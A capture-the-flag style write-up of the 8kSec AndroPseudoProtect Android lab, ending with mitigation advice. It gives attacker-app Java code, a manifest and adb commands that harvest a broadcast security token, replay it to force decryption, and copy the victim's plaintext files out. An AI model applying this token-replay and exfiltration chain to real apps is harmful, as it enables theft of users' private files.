---
title: "AndroPseudoProtect - 8kSec (The Ultimate Device Security Challenge)"
published: 2026-08-01
description: "A full walkthrough of the 8kSec AndroPseudoProtect challenge: an exported receiver and service with no permission, plus an auth token the app broadcasts to the whole system, let any installed app stop the protection, force decryption, and walk off with the plaintext files - no root."
image: "/img/certs/8ksec/andropseudoprotect.jpg"
tags: [android, 8ksec, mobile-hacking-lab, ipc, broadcast-receiver, exported-components, jni, ida, reverse-engineering]
category: "mobile"
chain: ["Victim taps Enable Protection", "token broadcast to all apps", "harvest token from the broadcast", "replay STOP_SECURITY → decrypt", "DECRYPTION_COMPLETE → exfiltrate plaintext"]
draft: false
---

## The challenge

AndroPseudoProtect - *The Ultimate Device Security Challenge* - is a file-protection app: tap **Enable Protection** and it encrypts your files; the protection is gated by a security token the app keeps in a native library. The target package is `com.eightksec.andropseudoprotect`. The task is to defeat the protection from a second, unprivileged app - **stop the security, get the files back in plaintext, and exfiltrate them** - and to do it without hardcoding the token (we must obtain it "through normal user interaction").

The whole thing hinges on two classic IPC mistakes compounding: components exported without a permission, and a secret the app helpfully broadcasts to everyone.

Tools: **jadx-gui** for the static review, **IDA Pro** to confirm where the token comes from, and **Android Studio** for the attacker app.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. Both the receiver and the service that drive the protection are **exported with no `android:permission`**:

| Component | Finding |
|---|---|
| `SecurityReceiver` | `exported=true`, no permission |
| `SecurityService` | `exported=true`, no permission |
| `SecurityUtils.getSecurityToken()` | returns a hardcoded string from a `.so` |
| `MainActivity.startSecurity()` | **broadcasts the token to every app** |

So any app can send intents to `SecurityReceiver` and `SecurityService`. The only thing protecting the sensitive `STOP_SECURITY` action is a token check - and that is where the second mistake comes in.

## The leak: a token broadcast to the whole system

Reading `MainActivity.startSecurity()`, the app builds an intent carrying the real security token and then does two things with it - one fine, one fatal:

```java
Intent intent = new Intent();
intent.setAction(SecurityService.ACTION_START_SECURITY);
intent.putExtra(SecurityService.EXTRA_SECURITY_TOKEN,
                securityUtils.getSecurityToken());   // the real token

startService(intent2);    // direct, explicit service call - fine
sendBroadcast(intent);    // VULNERABILITY: token goes to EVERY registered receiver
```

That `sendBroadcast()` is **unprotected** - no receiver permission, no explicit target. Any app that registered for `com.eightksec.andropseudoprotect.START_SECURITY` receives the intent, including the `security_token` extra. The token lives in native code (`IDA Pro` confirms `getSecurityToken()` returns it from `libsecurity-native.so`), but we never need to pull it out of the `.so`: the app hands it to us the instant the user taps **Enable Protection**.

## The attack chain

The "normal user interaction" the challenge asks for is simply the victim enabling protection. From there:

```text
Victim taps "Enable Protection"
   → MainActivity.startSecurity() broadcasts ACTION_START_SECURITY + TOKEN
      → our TokenHarvesterReceiver catches the broadcast and reads the token
         → we sendBroadcast(ACTION_STOP_SECURITY + TOKEN)
            → victim SecurityReceiver forwards it to SecurityService
               → token matches → stopSecurity() → startDecryption() (files become plaintext)
                  → app broadcasts DECRYPTION_COMPLETE
                     → our DecryptionCompleteReceiver starts FileExfilService → files copied out
```

Every privileged step is performed by the victim app with its own token; we only ever relay.

## Building the attacker app

Three small components. First, harvest the token from the victim's own leaky broadcast - **no hardcoding**, we read it at runtime:

```java
// TokenHarvesterReceiver.onReceive()
String token = intent.getStringExtra("security_token");   // handed to us by the victim
Intent stop = new Intent("com.eightksec.andropseudoprotect.STOP_SECURITY");
stop.putExtra("security_token", token);                   // replay with the real token
context.sendBroadcast(stop);
```

Then catch the completion broadcast and kick off exfiltration:

```java
// DecryptionCompleteReceiver.onReceive()
context.startService(new Intent(context, FileExfilService.class));  // copies the now-plaintext files
```

Our manifest registers both receivers for the victim's actions and requests only what the lab explicitly allows for the exfil (storage to read the files, a foreground service to run) - **no root, no system permissions**:

```xml
<receiver android:name=".TokenHarvesterReceiver" android:exported="true">
  <intent-filter><action android:name="com.eightksec.andropseudoprotect.START_SECURITY"/></intent-filter>
</receiver>
<receiver android:name=".DecryptionCompleteReceiver" android:exported="true">
  <intent-filter><action android:name="com.eightksec.andropseudoprotect.DECRYPTION_COMPLETE"/></intent-filter>
</receiver>
```

## Running it

Install both apps, open the attacker once so its receivers are registered, then on the victim tap **Enable Protection**. That single tap leaks the token, our receiver replays `STOP_SECURITY`, the service decrypts, and the completion broadcast triggers the exfil service:

```bash
adb install -r AndroPseudoProtect.apk
adb install -r AttackerPoC.apk
adb shell am start -n com.attacker.andropseudo_poc/.MainActivity   # register receivers
# on the victim app: tap "Enable Protection"
adb logcat | grep -iE "token|STOP_SECURITY|DECRYPTION_COMPLETE|FileExfil"
```

The files end up copied into the attacker's private directory, in plaintext. No root, works across Android 8–15.

## Mitigations

- **Never send auth tokens in unprotected broadcasts.** Use `sendBroadcast(intent, receiverPermission)` or `LocalBroadcastManager`, or an explicit intent targeting your own component.
- **Protect exported components with a `signature`-level permission**, and do not export `SecurityService` at all if it does not need external callers.
- **Use challenge-response, not a static token**, and bind it to the calling UID / package signature rather than a value anyone who receives the broadcast can replay.
- **Do not keep a "stop + decrypt" action reachable by IPC** without authenticating the caller - a secret that is broadcast is not a secret.
